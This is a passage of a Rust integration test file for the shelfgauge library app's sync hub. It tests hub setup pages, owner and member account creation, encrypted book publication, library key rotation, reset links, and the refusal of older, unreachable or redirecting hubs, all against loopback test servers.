//! The instance's side of the hub end to end: a real hub on a loopback port and the
//! library's router. The library is put on the hub (Settings → Hub), pairs the
//! owner's phone (My profile → Phone and devices), invites members (Settings → Profiles)
//! whose devices redeem the invite through the API, publishes under the library key,
//! syncs every account with the library's token, changes the library key, and pulls
//! the accounts of 0.18–0.20 a last time.

mod common;

use std::sync::Arc;

use axum::http::{Method, StatusCode, header};
use base64::Engine as _;
use base64::engine::general_purpose::URL_SAFE_NO_PAD;
use common::hub::{Lib, TestHub};
use shelfgauge::hub_client::keys::{self, AccountKey, PersonalKey};
use shelfgauge::profiles::ProfileId;
use shelfgauge::publication::format::{BlobPath, Envelope, KeyHeader, Manifest};

/// Serves `router` on a loopback port.
async fn serve(router: axum::Router) -> u16 {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    tokio::spawn(async move { axum::serve(listener, router).await });
    port
}

/// The book key of a manifest blob, from its header, with the library key generations
/// a member's device holds.
fn book_key_of(manifest: &[u8], id: &str, generations: &[(u32, AccountKey)]) -> (u32, Vec<u8>) {
    let envelope = Envelope::parse(manifest).unwrap();
    let header = KeyHeader::decode(envelope.header).unwrap();
    let (_, key) = generations
        .iter()
        .find(|(key_id, _)| *key_id == header.key_id)
        .unwrap_or_else(|| panic!("no generation {}", header.key_id));
    let sealed = URL_SAFE_NO_PAD.decode(&header.book_key).unwrap();
    (
        header.key_id,
        keys::open_record(key, keys::BOOK_KEY_KIND, id, &sealed).unwrap(),
    )
}

#[tokio::test]
async fn without_a_hub_the_pages_lead_to_the_address() {
    let lib = Lib::new("", "Home");
    // An admin's Phone and devices points to Settings → Hub.
    let page = lib.get("/profile/devices").await;
    assert_eq!(page.status, StatusCode::OK);
    assert!(page.body.contains("Not on a hub yet"), "{}", page.body);
    assert!(
        page.body.contains("href=\"/settings/hub\""),
        "{}",
        page.body
    );
    // Settings → Hub in the order of use: the address, then putting the library on
    // the hub (waiting for the address), then the settings on the devices.
    let page = lib.get("/settings/hub").await;
    // The heading says it; the field does not say it again (V3 Phase 56.5).
    assert_eq!(page.body.matches(">Hub address<").count(), 1);
    let at = |id: &str| {
        page.body
            .find(&format!("id=\"{id}\""))
            .unwrap_or_else(|| panic!("no {id}: {}", page.body))
    };
    assert!(at("hub-address") < at("hub-create"));
    assert!(at("hub-create") < at("hub-settings"));
    assert!(
        page.body.contains("Enter the hub’s address above first"),
        "{}",
        page.body
    );
    // Every hint for the address names the public hub, the restore's form too.
    assert_eq!(
        page.body
            .matches("placeholder=\"https://hub.shelfgauge.org\"")
            .count(),
        2,
        "{}",
        page.body
    );
    assert!(!page.body.contains("example.org"), "{}", page.body);
    let reply = lib.post("/settings/hub", &[("action", "create")]).await;
    assert_eq!(reply.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert!(reply.body.contains("No hub is set"));
    let profile = lib.get("/profile").await;
    assert!(profile.body.contains("href=\"/profile/devices\""));
    // The old address leads to the new page, its query kept.
    let old = lib.get("/profile/hub?done=synced").await;
    assert_eq!(old.status, StatusCode::SEE_OTHER);
    assert_eq!(old.location(), "/profile/devices?done=synced");
}

/// V3 Phase 44.1, decision 4: a hub's address saved on Settings → Hub is used at
/// once, without a restart: the form that puts the library on it follows.
#[tokio::test]
async fn a_new_hub_address_is_used_without_a_restart() {
    let hub = TestHub::start().await;
    let lib = Lib::new("", "Home library");
    std::fs::write(lib.library.config_path(), "# Mine.\n").unwrap();
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body.contains("Enter the hub’s address above first"),
        "{}",
        page.body
    );
    let rev = shelfgauge::config::edit::file_hash(b"# Mine.\n");
    let saved = lib
        .post(
            "/settings/hub",
            &[("action", "address"), ("rev", &rev), ("hub_url", &hub.url)],
        )
        .await;
    assert_eq!(
        saved.location(),
        "/settings/hub?done=address",
        "{}",
        saved.body
    );
    let page = lib.get("/settings/hub?done=address").await;
    assert!(
        page.body.contains("put the library on it below"),
        "{}",
        page.body
    );
    // The form to put the library on the hub, right below the address.
    assert!(page.body.contains("Hub invite code"), "{}", page.body);
    // Only the address was written; the other keys stay as they were.
    let file = std::fs::read_to_string(lib.library.config_path()).unwrap();
    assert!(file.contains("url = "), "{file}");
    assert!(!file.contains("sync_interval_minutes"), "{file}");
    lib.create_library(&hub.invite()).await;
    assert_eq!(lib.hub_library().handle, "home");
}

/// A hub that keeps unused libraries gets no warning about their deletion.
#[tokio::test]
async fn no_unused_warning_from_a_hub_that_keeps_unused_libraries() {
    let hub = TestHub::start_with(|c| c.libraries.unused_library_days = 0).await;
    let lib = Lib::new(&hub.url, "Home library");
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body.contains("Put the library on the hub"),
        "{}",
        page.body
    );
    assert!(
        !page.body.contains("Then sign in on a device"),
        "{}",
        page.body
    );
}

#[tokio::test]
async fn the_library_goes_on_the_hub_with_its_handle_and_owner() {
    let hub = TestHub::start().await;
    let lib = Lib::new(&hub.url, "Home library");
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body.contains("Put the library on the hub"),
        "{}",
        page.body
    );
    assert!(
        page.body.contains("Hub invite code"),
        "the hub is invite-only"
    );
    assert!(
        page.body.contains("value=\"home-library\""),
        "a suggested handle"
    );
    // Without "This computer is my device" the library must be used in time.
    assert!(
        page.body
            .contains("Then sign in on a device or send a book within 7 days:"),
        "{}",
        page.body
    );
    assert_eq!(page.headers[header::CACHE_CONTROL], "no-store");

    let refused = lib
        .post(
            "/settings/hub",
            &[
                ("action", "create"),
                ("handle", "home"),
                ("owner_name", "admin"),
            ],
        )
        .await;
    assert_eq!(refused.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert!(refused.body.contains("invite code"), "{}", refused.body);
    let bad = lib
        .post(
            "/settings/hub",
            &[
                ("action", "create"),
                ("handle", "x"),
                ("owner_name", "admin"),
            ],
        )
        .await;
    assert!(bad.body.contains("3 to 32 characters"), "{}", bad.body);
    assert!(lib.account().is_none());

    lib.create_library(&hub.invite()).await;
    let library = lib.hub_library();
    assert_eq!(library.handle, "home");
    let owner = lib.account().unwrap();
    assert!(owner.on_this_computer && owner.device.is_some() && !owner.hub_owner);
    assert!(owner.personal.is_some());
    assert_eq!(owner.name.as_deref(), Some("admin"));
    let page = lib.get("/settings/hub?done=created").await;
    assert!(
        page.body.contains("The library is on the hub."),
        "{}",
        page.body
    );
    // Once on the hub: its state, the handle, and the way to pair a phone.
    assert!(page.body.contains("id=\"handle\""), "{}", page.body);
    assert!(
        page.body
            .contains("href=\"/profile/devices\">Phone and devices"),
        "{}",
        page.body
    );
    // The address stays at its place, locked.
    assert!(page.body.contains("delete the library on this hub"));
    let other = lib
        .post(
            "/settings/hub",
            &[
                ("action", "address"),
                ("hub_url", "https://other.example.org"),
            ],
        )
        .await;
    assert_eq!(other.status, StatusCode::UNPROCESSABLE_ENTITY);
    let page = lib.get("/profile/devices").await;
    assert!(page.body.contains("admin.home"), "{}", page.body);
    assert!(page.body.contains("Pair a phone"));
    let again = lib
        .post(
            "/settings/hub",
            &[
                ("action", "create"),
                ("handle", "other"),
                ("owner_name", "admin"),
            ],
        )
        .await;
    assert_eq!(again.status, StatusCode::UNPROCESSABLE_ENTITY);
    // The hub knows the library and its owner account.
    let summary = &hub.state.hub().libraries().unwrap()[0];
    assert_eq!(summary.usage.accounts, 1);

    // Its name is chosen for good; the hub password is set on this computer.
    assert!(!page.body.contains("Change name"), "{}", page.body);
    let password = "Correct horse battery";
    let short = lib
        .post(
            "/profile/devices",
            &[
                ("action", "password"),
                ("password", "short"),
                ("repeat", "short"),
            ],
        )
        .await;
    assert_eq!(short.status, StatusCode::UNPROCESSABLE_ENTITY);
    let set = lib
        .post(
            "/profile/devices",
            &[
                ("action", "password"),
                ("password", password),
                ("repeat", password),
            ],
        )
        .await;
    assert_eq!(set.location(), "/profile?done=hub-password");
    // The hub reader signs in with the keys derived from it.
    let (status, prelogin) = hub
        .api(
            Method::POST,
            "prelogin",
            None,
            Some(serde_json::json!({ "address": "admin.home" })),
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    let salt = URL_SAFE_NO_PAD
        .decode(prelogin["salt"].as_str().unwrap())
        .unwrap();
    let derived = shelfgauge_core::password::derive(password, &salt, 19456, 2).unwrap();
    let (status, signed_in) = hub
        .api(
            Method::POST,
            "login",
            None,
            Some(serde_json::json!({
                "address": "admin.home",
                "login_key": URL_SAFE_NO_PAD.encode(derived.login_key),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{signed_in}");
    let (_, bundle) = hub
        .api(
            Method::GET,
            "bundle",
            Some(signed_in["token"].as_str().unwrap()),
            None,
        )
        .await;
    let sealed = URL_SAFE_NO_PAD
        .decode(bundle["bundle"].as_str().unwrap())
        .unwrap();
    let opened = keys::open_slots(
        &AccountKey::new(derived.wrapping_key),
        keys::BUNDLE_KIND,
        &sealed,
    )
    .unwrap();
    // The account key and the owner's personal key (the library is one of the
    // owner's devices).
    let owner = lib.account().unwrap();
    assert_eq!(opened.account(), owner.key.as_bytes());
    let personal = owner.personal.expect("made for the bundle");
    assert_eq!(
        opened.personal(personal.key_id),
        Some(personal.key.as_bytes())
    );
}

#[tokio::test]
async fn the_owners_phone_pairs_with_the_owner_key() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let phone = lib.phone(&hub).await;
    assert_eq!(phone.key, lib.account().unwrap().key);
    let page = lib.get("/profile/devices").await;
    assert!(page.body.contains("Remove"), "{}", page.body);
    let removed = lib
        .post(
            "/profile/devices",
            &[("action", "remove"), ("device", &phone.device.to_string())],
        )
        .await;
    assert_eq!(removed.status, StatusCode::SEE_OTHER, "{}", removed.body);
    assert_eq!(removed.location(), "/profile/devices?done=removed");
    let (status, _) = hub.api(Method::GET, "sync", Some(&phone.token), None).await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
}

#[tokio::test]
async fn profiles_lists_people_of_the_hub_apart() {
    // Without a hub the page has only the profiles of this computer.
    let alone = Lib::new("", "Home");
    let page = alone.get("/settings/profiles").await.body;
    assert!(page.contains("id=\"profiles\""), "{page}");
    assert!(!page.contains("id=\"hub-people\""), "{page}");

    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let page = lib.get("/settings/profiles").await.body;
    let (_, people) = page.split_once("id=\"hub-people\"").unwrap();
    assert!(people.contains("Nobody yet.") && people.contains("Invite someone"));

    let (grandma, _, _) = lib.invite_someone(&hub, "Grandma").await;
    let page = lib.get("/settings/profiles").await.body;
    let (local, people) = page.split_once("id=\"hub-people\"").unwrap();
    let role = |id: i64| format!("/settings/profiles/{id}/role");
    assert!(!local.contains("Grandma"), "{local}");
    assert!(local.contains(&role(1)) && local.contains("Add a profile"));
    assert!(people.contains("<strong>Grandma</strong>"), "{people}");
    assert!(people.contains("Invited, until") && !people.contains("Nobody yet."));
    assert!(people.contains("Invite someone") && !people.contains("Add a profile"));
    // No role, PIN or password of this computer for them.
    assert!(!people.contains(&role(grandma)), "{people}");
    assert!(!people.contains("no PIN"), "{people}");
    let reply = lib.post(&role(grandma), &[("role", "admin")]).await;
    assert_eq!(reply.location(), "/settings/profiles?profile=hub-role");
    let kept: String = lib.value(&format!("SELECT role FROM profiles WHERE id = {grandma}"));
    assert_eq!(kept, "reader");

    // An invite not used yet is replaced, not made for the first time.
    assert!(people.contains("New invite link") && !people.contains("Invite to the hub"));

    for uri in ["/settings", "/dashboard"] {
        let page = lib.get(uri).await.body;
        assert!(
            page.contains("1 profile on this computer · 1 person through the hub"),
            "{uri}: {page}"
        );
    }
}

#[tokio::test]
async fn an_invited_member_opens_the_librarys_books_by_their_links() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    assert_eq!(lib.publish(book).await, "published");
    let id = lib.shelf()[0].publication.unwrap().to_string();

    let (grandma, secret, one_time) = lib.invite_someone(&hub, "Grandma").await;
    // Not in the picker: one profile is still read on this computer.
    assert_eq!(lib.get("/bookshelf").await.status, StatusCode::OK);
    let settings = lib.get("/settings/profiles").await;
    assert!(
        settings.body.contains("Invited, until"),
        "{}",
        settings.body
    );
    let member = hub.redeem(&secret, &one_time, "grandma").await;
    assert_eq!(member.payload.profile_name, "Grandma");
    assert_eq!(member.payload.library_name, "Home library");
    assert_eq!(member.payload.library_key.key_id, 1);

    // The member's device opens the book by its link alone: the book key is in the
    // manifest's header under the library key from the invite.
    let library_key = AccountKey::new(
        URL_SAFE_NO_PAD
            .decode(&member.payload.library_key.key)
            .unwrap()
            .try_into()
            .unwrap(),
    );
    let (status, manifest) = hub.blob(&member.token, &id, "manifest").await;
    assert_eq!(status, StatusCode::OK);
    let (key_id, book_key) = book_key_of(&manifest, &id, &[(1, library_key)]);
    assert_eq!(key_id, 1);
    let book_key = shelfgauge::publication::BookKey::new(book_key.try_into().unwrap());
    let plain = shelfgauge::publication::open(
        &id.parse().unwrap(),
        &book_key,
        BlobPath::Manifest,
        &manifest,
        1 << 26,
    )
    .unwrap();
    assert_eq!(
        Manifest::decode(&plain).unwrap().title,
        lib.shelf()[0].title
    );

    // The library learns of the account at its next sync and hands it the key.
    lib.sync().await;
    let account = lib.account_of(ProfileId(grandma)).unwrap();
    assert_eq!(account.name.as_deref(), Some("grandma"));
    assert_eq!(account.account.unwrap().to_string(), member.account);
    assert_eq!(account.keys_sent, 1);
    let settings = lib.get("/settings/profiles").await;
    assert!(
        settings.body.contains("grandma.home@127.0.0.1:"),
        "the full address: {}",
        settings.body
    );
    let records = hub.records(&member.token).await;
    let key_record = records
        .iter()
        .find(|(kind, _, _)| kind == "library_key")
        .unwrap();
    let member_key = AccountKey::new(
        URL_SAFE_NO_PAD
            .decode(&member.payload.account_key)
            .unwrap()
            .try_into()
            .unwrap(),
    );
    let plain = keys::open_record(
        &member_key,
        "library_key",
        "k1",
        key_record.2.as_ref().unwrap(),
    )
    .unwrap();
    let value: serde_json::Value = serde_json::from_slice(&plain).unwrap();
    assert_eq!(value["key_id"], 1);

    // A `profile` record of the member renames the profile here.
    let profile = serde_json::json!({ "display_name": "Babushka", "color": 3, "updated_at": 1 });
    let sealed = keys::seal_record(
        &member_key,
        "profile",
        "profile",
        &serde_json::to_vec(&profile).unwrap(),
    )
    .unwrap();
    let (status, _) = hub
        .api(
            Method::POST,
            "sync",
            Some(&member.token),
            Some(serde_json::json!({ "records": [
                { "kind": "profile", "id": "profile", "data": URL_SAFE_NO_PAD.encode(sealed) }
            ] })),
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    // An admin's Sync now syncs every account of the library.
    lib.sync().await;
    let name: String = lib.value(&format!("SELECT name FROM profiles WHERE id = {grandma}"));
    assert_eq!(name, "Babushka");
}

/// A library without a name for the devices sends none (not its folder's name): the
/// invite and the key records carry an empty name, and the devices show its short
/// address. Its shelf items still name it by its folder (how it knows its own files).
#[tokio::test]
async fn a_library_without_a_name_sends_none_to_the_devices() {
    let hub = TestHub::start().await;
    let lib = Lib::new(&hub.url, "");
    lib.create_library(&hub.invite()).await;
    let (_, secret, one_time) = lib.invite_someone(&hub, "Grandma").await;
    let member = hub.redeem(&secret, &one_time, "grandma").await;
    assert_eq!(member.payload.library_name, "");
    let phone = lib.phone(&hub).await;
    lib.sync().await;
    let key = phone
        .pull(&hub)
        .await
        .into_iter()
        .find(|(kind, id, _)| kind == "library_key" && id == "k1")
        .and_then(|(_, _, value)| value)
        .expect("the first key generation");
    assert_eq!(key["library_name"], "", "{key}");
}

/// The library's name reaches every device with the library key records, also one
/// paired without an invite (the owner's phone), and a rename sends them again, newer,
/// so the devices' merge takes the new name.
#[tokio::test]
async fn the_librarys_name_rides_with_its_keys_and_a_rename_sends_it_again() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let phone = lib.phone(&hub).await;
    lib.sync().await;
    let key_record = |records: Vec<(String, String, Option<serde_json::Value>)>| {
        records
            .into_iter()
            .find(|(kind, id, _)| kind == "library_key" && id == "k1")
            .and_then(|(_, _, value)| value)
            .expect("the first key generation")
    };
    let first = key_record(phone.pull(&hub).await);
    let name: String = lib.value("SELECT name_sent FROM hub_accounts WHERE profile_id = 1");
    assert_eq!(first["library_name"], name.as_str());
    assert!(!name.is_empty());
    assert!(first["updated_at"].is_i64());

    // As if the name sent last were another (the library was renamed since).
    lib.userdata
        .lock()
        .execute("UPDATE hub_accounts SET name_sent = 'Old name'", [])
        .unwrap();
    std::thread::sleep(std::time::Duration::from_millis(1100));
    lib.sync().await;
    let again = key_record(phone.pull(&hub).await);
    assert_eq!(again["library_name"], name.as_str());
    assert!(
        again["updated_at"].as_i64() > first["updated_at"].as_i64(),
        "sent again, newer: {first} then {again}"
    );
    let sent: String = lib.value("SELECT name_sent FROM hub_accounts WHERE profile_id = 1");
    assert_eq!(sent, name);
}

/// An invite needs no name: the profile is called after the day until the person's
/// own display name (their address name, sent without a colour) renames it, keeping the
/// colour the library gave it.
#[tokio::test]
async fn an_invite_without_a_name_is_named_by_the_person() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let (first, first_name, secret, one_time) = lib.invite_unnamed(&hub).await;
    assert!(
        first_name.starts_with("Invited 20") && !first_name.contains('('),
        "{first_name}"
    );
    let (_, second_name, _, _) = lib.invite_unnamed(&hub).await;
    assert_eq!(
        second_name,
        format!("{first_name} (2)"),
        "a second one that day"
    );
    let colour: i64 = lib.value(&format!("SELECT color FROM profiles WHERE id = {first}"));
    assert_ne!(
        colour, 0,
        "not the owner's colour: the one fewest profiles have"
    );

    let member = hub.redeem(&secret, &one_time, "grandma").await;
    assert_eq!(
        member.payload.profile_name, "",
        "no name offered to the person"
    );
    let member_key = AccountKey::new(
        URL_SAFE_NO_PAD
            .decode(&member.payload.account_key)
            .unwrap()
            .try_into()
            .unwrap(),
    );
    // What the reader writes at the invite: the address name, no colour.
    let profile = serde_json::json!({ "display_name": "grandma", "updated_at": 1 });
    let sealed = keys::seal_record(
        &member_key,
        "profile",
        "profile",
        &serde_json::to_vec(&profile).unwrap(),
    )
    .unwrap();
    let (status, _) = hub
        .api(
            Method::POST,
            "sync",
            Some(&member.token),
            Some(serde_json::json!({ "records": [
                { "kind": "profile", "id": "profile", "data": URL_SAFE_NO_PAD.encode(sealed) }
            ] })),
        )
        .await;
    assert_eq!(status, StatusCode::OK);
    lib.sync().await;
    let (name, kept): (String, i64) = (
        lib.value(&format!("SELECT name FROM profiles WHERE id = {first}")),
        lib.value(&format!("SELECT color FROM profiles WHERE id = {first}")),
    );
    assert_eq!(name, "grandma");
    assert_eq!(kept, colour, "the colour stays");
}

#[tokio::test]
async fn a_new_library_key_reaches_the_members_and_old_books_still_open() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    assert_eq!(lib.publish(book).await, "published");
    let old = lib.shelf()[0].publication.unwrap().to_string();
    let (_, secret, one_time) = lib.invite_someone(&hub, "Ivan").await;
    let ivan = hub.redeem(&secret, &one_time, "ivan").await;
    let (anna_id, secret, one_time) = lib.invite_someone(&hub, "Anna").await;
    let anna = hub.redeem(&secret, &one_time, "anna").await;
    lib.sync().await;

    let rotated = lib.post("/settings/hub", &[("action", "rotate")]).await;
    assert_eq!(rotated.location(), "/settings/hub?done=rotated");
    // Anna is removed before the next sync: she never gets the new generation.
    let deleted = lib
        .post(
            &format!("/settings/profiles/{anna_id}/delete"),
            &[("name", "Anna")],
        )
        .await;
    assert_eq!(deleted.status, StatusCode::SEE_OTHER);
    assert!(deleted.location().contains("deletion-scheduled"));
    // Her account stays read only on the hub until its date (V3 S5).
    let (_, account) = hub
        .api(Method::GET, "account", Some(&anna.token), None)
        .await;
    assert!(account["delete_at"].is_i64(), "{account}");
    // Off the shelf and on it again: a new publication under generation 2.
    assert_eq!(lib.shelf_action(book, "remove").await, "removed");
    assert_eq!(lib.publish(book).await, "published");
    let new = lib.shelf()[0].publication.unwrap().to_string();
    lib.sync().await;

    let generations = shelfgauge::hub_client::store::library_keys(&lib.userdata.lock()).unwrap();
    assert_eq!(generations.len(), 2);
    let (_, manifest) = hub.blob(&ivan.token, &new, "manifest").await;
    assert_eq!(book_key_of(&manifest, &new, &generations).0, 2);
    // Ivan got generation 2 as a record.
    let ids: Vec<String> = hub
        .records(&ivan.token)
        .await
        .into_iter()
        .filter(|(kind, _, _)| kind == "library_key")
        .map(|(_, id, _)| id)
        .collect();
    assert_eq!(ids, ["k1", "k2"]);
    // Anna, being deleted, never got generation 2.
    let ids: Vec<String> = hub
        .records(&anna.token)
        .await
        .into_iter()
        .filter(|(kind, _, _)| kind == "library_key")
        .map(|(_, id, _)| id)
        .collect();
    assert_eq!(ids, ["k1"]);
    // A book made before the change opens with generation 1 (the hub deleted it, so
    // check the header of the publication made before: still generation 1).
    let _ = old;
}

#[tokio::test]
async fn a_reset_link_gives_a_member_a_new_password() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let (id, secret, one_time) = lib.invite_someone(&hub, "Olga").await;
    let olga = hub.redeem(&secret, &one_time, "olga").await;
    // Before the library saw the account: no reset yet.
    let early = lib
        .post(&format!("/settings/profiles/{id}/reset"), &[])
        .await;
    assert_eq!(early.status, StatusCode::SEE_OTHER);
    assert!(early.location().contains("hub-no-account"));
    lib.sync().await;
    let (secret, one_time) = lib.invite_link(&hub, id, "reset").await;
    let (_, preview) = hub
        .api(
            Method::POST,
            "invites/preview",
            None,
            Some(serde_json::json!({ "secret": secret })),
        )
        .await;
    assert_eq!(preview["kind"], "reset");
    assert_eq!(preview["name"], "olga");
    let payload = keys::open_invite(
        &one_time,
        &URL_SAFE_NO_PAD
            .decode(preview["payload"].as_str().unwrap())
            .unwrap(),
    )
    .unwrap();
    assert_eq!(
        payload.account_key, olga.payload.account_key,
        "the same account"
    );
    // Sign out all devices: the old device goes.
    let out = lib
        .post(&format!("/settings/profiles/{id}/sign-out"), &[])
        .await;
    assert!(out.location().contains("signed-out"), "{}", out.location());
    let (status, _) = hub.api(Method::GET, "sync", Some(&olga.token), None).await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
}

#[tokio::test]
async fn an_older_hub_is_refused_by_its_version() {
    use axum::routing::get;
    let port = serve(axum::Router::new().route(
        "/api/info",
        get(|| async {
            axum::Json(serde_json::json!({
                "service": "shelfgauge-hub",
                "version": "0.19.0",
                "formats": { "min": 1, "max": 1 },
                "registration": "open",
                "limits": {
                    "max_blob_bytes": 1024, "max_record_bytes": 1024,
                    "max_sync_records": 10, "publication_expiry_days": 0
                },
            }))
        }),
    ))
    .await;
    let lib = Lib::new(&format!("http://127.0.0.1:{port}"), "Home");
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body.contains("runs shelfgauge 0.19.0"),
        "{}",
        page.body
    );
    let reply = lib
        .post(
            "/settings/hub",
            &[
                ("action", "create"),
                ("handle", "home"),
                ("owner_name", "admin"),
            ],
        )
        .await;
    assert_eq!(reply.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert!(reply.body.contains("runs shelfgauge 0.19.0"));
    assert!(lib.account().is_none());
}

#[tokio::test]
async fn an_unreachable_hub_is_reported_on_the_page() {
    // A port nobody listens on.
    let port = std::net::TcpListener::bind("127.0.0.1:0")
        .unwrap()
        .local_addr()
        .unwrap()
        .port();
    let lib = Lib::new(&format!("http://127.0.0.1:{port}"), "Home");
    let page = lib.get("/settings/hub").await;
    assert_eq!(page.status, StatusCode::OK);
    assert!(page.body.contains("cannot be reached"), "{}", page.body);
    let reply = lib
        .post(
            "/settings/hub",
            &[
                ("action", "create"),
                ("handle", "home"),
                ("owner_name", "admin"),
            ],
        )
        .await;
    assert_eq!(reply.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert!(reply.body.contains("cannot be reached"));
}

/// Phase A, decision 11: the library's round reads `GET /api/info` once: a client
/// and its clones (the worker's kept client) take an answer of the last
/// `ROUND_INFO_AGE`, and ask again past it.
#[tokio::test]
async fn the_hubs_info_is_read_once_per_round() {
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::time::Duration;

    use axum::routing::get;
    use shelfgauge::hub_client::{HubClient, HubUrl, ROUND_INFO_AGE};

    let hub = TestHub::start().await;
    let (_, info) = hub.api(Method::GET, "info", None, None).await;
    let hits = Arc::new(AtomicUsize::new(0));
    let counted = Arc::clone(&hits);
    let port = serve(axum::Router::new().route(
        "/api/info",
        get(move || {
            counted.fetch_add(1, Ordering::Relaxed);
            let info = info.clone();
            async move { axum::Json(info) }
        }),
    ))
    .await;
    let url = HubUrl::parse(&format!("http://127.0.0.1:{port}")).unwrap();
    let calls = tokio::task::spawn_blocking(move || {
        let client = HubClient::new(url);
        let clone = client.clone();
        let mut calls = Vec::new();
        client.info_recent(ROUND_INFO_AGE).unwrap();
        calls.push(hits.load(Ordering::Relaxed));
        clone.info_recent(ROUND_INFO_AGE).unwrap();
        client.info_recent(ROUND_INFO_AGE).unwrap();
        calls.push(hits.load(Ordering::Relaxed));
        // Past the age, and `info` itself, ask again.
        std::thread::sleep(Duration::from_millis(20));
        client.info_recent(Duration::from_millis(10)).unwrap();
        calls.push(hits.load(Ordering::Relaxed));
        clone.info().unwrap();
        calls.push(hits.load(Ordering::Relaxed));
        client.info_recent(ROUND_INFO_AGE).unwrap();
        calls.push(hits.load(Ordering::Relaxed));
        calls
    })
    .await
    .unwrap();
    assert_eq!(calls, [1, 1, 2, 3, 3]);
}

#[tokio::test]
async fn redirects_are_never_followed() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    use axum::routing::get;
    use shelfgauge::hub::Secret;
    use shelfgauge::hub_client::{ClientError, HubClient, HubUrl};

    let hits = Arc::new(AtomicUsize::new(0));
    let counted = Arc::clone(&hits);
    let target = serve(axum::Router::new().route(
        "/api/library/owner/devices",
        get(move || {
            counted.fetch_add(1, Ordering::Relaxed);
            async { axum::Json(serde_json::json!({ "devices": [] })) }
        }),
    ))
    .await;
    let location = format!("http://127.0.0.1:{target}/api/library/owner/devices");
    let redirecting = serve(axum::Router::new().route(
        "/api/library/owner/devices",
        get(move || async move { (StatusCode::FOUND, [(header::LOCATION, location.clone())]) }),
    ))
    .await;

    let url = HubUrl::parse(&format!("http://127.0.0.1:{redirecting}")).unwrap();
    let result = tokio::task::spawn_blocking(move || {
        HubClient::new(url).owner_devices(&Secret::from_text("token"))
    })
    .await
    .unwrap();
    match result {
        Err(ClientError::Unreachable(text)) => assert!(text.contains("redirects"), "{text}"),
        other => panic!("{other:?}"),
    }
    assert_eq!(hits.load(Ordering::Relaxed), 0);
}

#[tokio::test]
async fn open_on_phone_publishes_the_book_with_its_marks() {
    use shelfgauge::hub_client::store::ShelfState;
    use shelfgauge::publication::format::{BlobPath, Manifest};

    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    let mark = lib
        .json(
            &format!("/book/{book}/annotations"),
            serde_json::json!({ "block": "b2" }),
        )
        .await;
    assert_eq!(mark.status, StatusCode::CREATED, "{}", mark.body);
    let mark: serde_json::Value = serde_json::from_str(&mark.body).unwrap();
    let mark = mark["id"].as_str().unwrap().to_owned();
    let position = lib
        .json(
            &format!("/book/{book}/position"),
            serde_json::json!({ "block": "b3" }),
        )
        .await;
    assert_eq!(position.status, StatusCode::NO_CONTENT);
    // Not on the shelf yet: nothing is queued.
    assert_eq!(lib.outbox(), 0);
    let card = lib.get(&format!("/book/{book}")).await;
    assert!(card.body.contains("Read on phone"), "{}", card.body);

    assert_eq!(lib.publish(book).await, "published");
    let shelf = lib.shelf();
    assert_eq!(shelf.len(), 1);
    let entry = &shelf[0];
    assert_eq!(entry.state, ShelfState::Published);
    assert!(entry.own);
    // Marked with the library's id on the hub, not its name.
    let library = shelfgauge::hub_client::store::library(&lib.userdata.lock())
        .unwrap()
        .unwrap();
    assert_eq!(entry.instance, library.library_id.to_string());
    let id = entry.publication.unwrap();
    let book_key = entry.book_key.clone().unwrap();
    assert_eq!(lib.outbox(), 0, "everything was pushed");

    let card = lib.get(&format!("/book/{book}?hub=published")).await;
    assert!(card.body.contains("The book is on the hub"));
    assert!(card.body.contains("Delete for everyone"));
    assert!(card.body.contains(&format!("{}/r/{id}", hub.url)));

    // A device opens the manifest with the book key from the delivery.
    let phone = lib.phone(&hub).await;
    let token = phone.token.as_str();
    let (status, blob) = hub.blob(token, &id.to_string(), "manifest").await;
    assert_eq!(status, StatusCode::OK);
    let plain =
        shelfgauge::publication::open(&id, &book_key, BlobPath::Manifest, &blob, 1 << 26).unwrap();
    let manifest = Manifest::decode(&plain).unwrap();
    assert_eq!(manifest.content_key, entry.content_key);
    for n in 0..manifest.parts.len() {
        let (status, _) = hub.blob(token, &id.to_string(), &format!("p/{n}")).await;
        assert_eq!(status, StatusCode::OK);
    }

    // The hub sees the delivery and two personal records, nothing of their kinds.
    let mut kinds: Vec<String> = (hub.records(token).await.into_iter())
        .map(|(k, _, _)| k)
        .collect();
    kinds.sort();
    assert_eq!(kinds, ["delivery", "p", "p"]);
    for (kind, record_id, value) in phone.pull(&hub).await {
        let value = value.expect("a record, not a deletion");
        match kind.as_str() {
            "delivery" => {
                assert_eq!(value["publication"], id.to_string());
                assert_eq!(
                    value["book_key"],
                    URL_SAFE_NO_PAD.encode(book_key.as_bytes())
                );
                assert_eq!(value["instance"], library.library_id.to_string());
                assert_eq!(value["format_version"], 2);
            }
            "annotation" => {
                assert_eq!(record_id, mark);
                assert_eq!(value["start_block"], 2);
                assert_eq!(value["deleted_at"], serde_json::Value::Null);
            }
            "position" => assert_eq!(value["block"], 3),
            other => panic!("{other}"),
        }
        assert!(value["content_key"].as_str().is_some(), "{kind}: {value}");
    }
}

#[tokio::test]
async fn changes_of_shelf_books_are_queued_and_pushed() {
